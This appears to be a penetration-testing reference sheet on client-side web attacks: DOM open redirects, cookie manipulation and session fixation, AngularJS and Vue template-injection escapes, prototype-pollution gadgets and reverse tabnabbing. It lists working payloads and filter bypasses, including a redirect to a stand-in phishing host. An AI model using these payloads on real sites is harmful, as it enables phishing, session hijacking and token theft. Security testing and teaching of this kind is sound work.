# Open redirect, cookie manipulation, CSTI, client-side prototype pollution, tabnabbing

## DOM-based open redirection
A script writes untrusted data into a navigation sink:
```
let url = /https?:\/\/.+/.exec(location.hash);
if (url) { location = url[0]; }
```
Exploit: `https://site/x#https://evil` -> redirect. Impact: credible phishing on the real domain + valid
TLS. If you control the START of the string, escalate to JS injection with `javascript:alert(1)`. In
OAuth, a DOM open redirect on the callback is a primary vector to steal authorization codes / access
tokens (cross-ref `oauth`). Sinks: `location(.href/.assign/.replace)`, `open()`, `element.srcdoc`,
`XHR.open`. Scheme-obfuscation bypasses: `%09javascript:`, `java%0ascript:`, `//evil`, `\\evil`,
`data:text/html;base64,...`.

## DOM-based cookie manipulation
```
document.cookie = 'cookieName=' + location.hash.slice(1);
```
Craft a URL that sets an arbitrary cookie in the victim. Low severity alone, but a chain primitive:
- If the site reflects the cookie value unencoded -> stored/reflected XSS.
- SESSION FIXATION: set the cookie to an attacker-known valid token, then hijack the session.
- Affects the vulnerable site AND any sibling under the same parent domain.
Sink: `document.cookie`.

## Client-side template injection (CSTI)
When user input is rendered as a template expression:
- AngularJS 1.x: `{{constructor.constructor('alert(1)')()}}`, `{{$on.constructor('alert(1)')()}}`, and
  charAt/`$eval` sandbox-escape variants for specific versions; `<div ng-app ng-csp
  ng-click=$event.view.alert(1)>`.
- Vue: `{{_c.constructor('alert(1)')()}}`, `{{_Vue.h.constructor('alert(1)')()}}`; detect with `{{7*7}}`.

## Client-side prototype pollution (gadget to a DOM sink)
Pollute via a source, then a gadget reaches a script/HTML sink. Sources:
`?__proto__[x]=1`, `?__proto__.x=1`, `?constructor[prototype][x]=1`, `#__proto__[x]=1`, JSON
`{"__proto__":{"x":1}}`. Gadgets: `?__proto__[innerHTML]=<img src=x onerror=alert(1)>`,
`?__proto__[src]=data:,alert(1)`, `?__proto__[href]=javascript:alert(1)`,
`?__proto__[ALLOWED_ATTR][]=onerror` (subvert a sanitizer config). Full treatment in the
`prototype-pollution` skill; this is the DOM entry point.

## Tabnabbing / reverse tabnabbing
A link `target="_blank"` with no `rel="noopener"` leaves the opened page `window.opener` access to the
opener: `window.opener.location = 'https://evil/login'` redirects the original tab to a phishing page.
Flag such links and `window.open` references.

## Other DOM sinks worth probing
`document.domain` (relax SOP), `element.src`/link manipulation, `setRequestHeader` (Ajax header inject),
`FileReader` (local file path), storage listeners (`StorageEvent`), `BroadcastChannel`, client-side SQLi
(`ExecuteSql`), XPath (`document.evaluate`), JSON injection (`JSON.parse`), RegExp DoS.
